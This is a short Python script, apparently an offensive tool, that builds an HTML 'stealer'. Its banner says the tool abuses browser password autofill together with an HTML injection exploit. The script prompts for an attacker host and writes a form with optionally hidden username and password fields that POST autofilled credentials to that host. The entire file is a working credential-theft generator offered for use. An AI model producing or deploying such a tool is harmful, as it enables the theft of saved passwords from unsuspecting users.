import os

print("""
 ▄▄▄▄    █    ██  ██▓ ██▓    ▓█████▄ ▓█████  ██▀███  
▓█████▄  ██  ▓██▒▓██▒▓██▒    ▒██▀ ██▌▓█   ▀ ▓██ ▒ ██▒
▒██▒ ▄██▓██  ▒██░▒██▒▒██░    ░██   █▌▒███   ▓██ ░▄█ ▒
▒██░█▀  ▓▓█  ░██░░██░▒██░    ░▓█▄   ▌▒▓█  ▄ ▒██▀▀█▄  
░▓█  ▀█▓▒▒█████▓ ░██░░██████▒░▒████▓ ░▒████▒░██▓ ▒██▒
░▒▓███▀▒░▒▓▒ ▒ ▒ ░▓  ░ ▒░▓  ░ ▒▒▓  ▒ ░░ ▒░ ░░ ▒▓ ░▒▓░
▒░▒   ░ ░░▒░ ░ ░  ▒ ░░ ░ ▒  ░ ░ ▒  ▒  ░ ░  ░  ░▒ ░ ▒░
 ░    ░  ░░░ ░ ░  ▒ ░  ░ ░    ░ ░  ░    ░     ░░   ░ 
 ░         ░      ░      ░  ░   ░       ░  ░   ░     
      ░                       ░                      """)
print("These stealer abuses the autofill machanism ")
print("of modern browser to autofill there password")
print("into an html input field, this only works in combination")
print("with an HTML code execution exploit! \n\n")


def questions():
    print("Enter the host domain/ip")
    host = input(">>>   ")
    print("Enter name of username and password input field (e.g. _username, _password)")
    print("name for username")
    username = input(">>>   ")
    print("Name for password")
    password = input(">>>   ")
    print("Enter what the send button should say")
    button_content = input(">>>     ")
    print("Enter output filename")
    filename = input(">>>   ")
    print("Should input fields be hidden? Please type yes or no")
    is_hidden = input(">>>  ")
    if is_hidden == "yes":
        is_hidden = True
    else:
        is_hidden = False
    builder(host, username, password, button_content, filename, is_hidden)




def builder(host, username, password, button, filename, is_hidden):
    hidden_attr = 'hidden' if is_hidden else ''
    code = f"""
<form action="{host}" method="POST">
    <input type="text" name="{username}" {hidden_attr}>
    <input type="password" name="{password}" {hidden_attr}>
    <input type="submit" value="{button}">
</form>"""
    deployer(code, filename)
    

def deployer(code, filename):
    path = os.path.dirname(os.path.abspath(__file__))
    os.chdir(path)
    finalname = filename + ".html"
    with open(finalname, "w") as f:
        f.write(code)
    print("succesfully build HTML stealer!")


if __name__ == "__main__":
    questions()

